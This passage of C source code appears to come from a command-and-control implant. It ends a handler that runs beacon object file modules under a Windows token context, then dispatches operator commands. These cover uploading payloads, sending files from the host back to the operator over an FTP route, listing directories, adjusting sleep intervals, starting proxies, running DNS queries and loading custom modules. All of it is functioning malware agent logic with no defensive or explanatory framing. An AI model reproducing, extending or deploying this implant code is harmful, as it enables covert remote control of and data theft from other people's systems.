    execute_bof(s, mem, obj, obj_len, export_name, tokens, tokenc, dep_checksum,
                out);
#if C2_PLATFORM_WINDOWS
    c2_win_token_context_end();
#endif
    free(tokbuf);
    free(obj);
    return;
  }
#endif

  /* Unreachable: the type was validated above. */
  free(invocation);
  free(tokbuf);
  free(obj);
  obuf_append_lit(out, "custom_module: unsupported module type\n");
}

#endif

void dispatch(const c2_msgtun *m, c2_agent_session *s, c2_memfile *mem,
              obuf *out) {
  if (m->cmd_slice.count == 0)
    return;

  /* Command names may arrive C2-prefixed ("!stat", "!ls_dir"); strip the '!'
   * so one handler covers both the core and C2 spellings. */
  c2_str name = m->cmd_slice.items[0];
  if (name.ptr != NULL && name.len > 0 && name.ptr[0] == '!') {
    name.ptr++;
    name.len--;
  }

  if (cmd_eq(name, "download") || cmd_eq(name, "put")) {
    /* An operator upload is the module-payload fetch with a destination. */
    run_download(s, mem, &m->cmd_slice, out);
  } else if (cmd_eq(name, "get")) {
    /* Operator download: stream a file back over the FTP route, or list a
     * directory for the operator to fetch file by file. */
    run_get(s, &m->cmd_slice, out);
  } else if (cmd_eq(name, "ls_dir")) {
    run_ls_dir(&m->cmd_slice, out);
  } else if (cmd_eq(name, "stat")) {
    run_stat(&m->cmd_slice, out);
  } else if (cmd_eq(name, "set_sleep")) {
    run_set_sleep(&m->cmd_slice, out);
  } else if (cmd_eq(name, "proxy_tune")) {
    run_proxy_tune(&m->cmd_slice, out);
  } else if (cmd_eq(name, "dns_query")) {
    run_dns_query(&m->cmd_slice, out);
#if C2_AGENT_ENABLE_BOF || C2_AGENT_ENABLE_RVVM
  } else if (cmd_eq(name, "proxy_start")) {
    run_proxy_start(s, mem, &m->cmd_slice, out);
  } else if (cmd_eq(name, "custom_module")) {
    run_custom_module(s, mem, &m->cmd_slice, out);
#endif
  } else {
    obuf_append_lit(out, "unsupported command\n");
  }
}
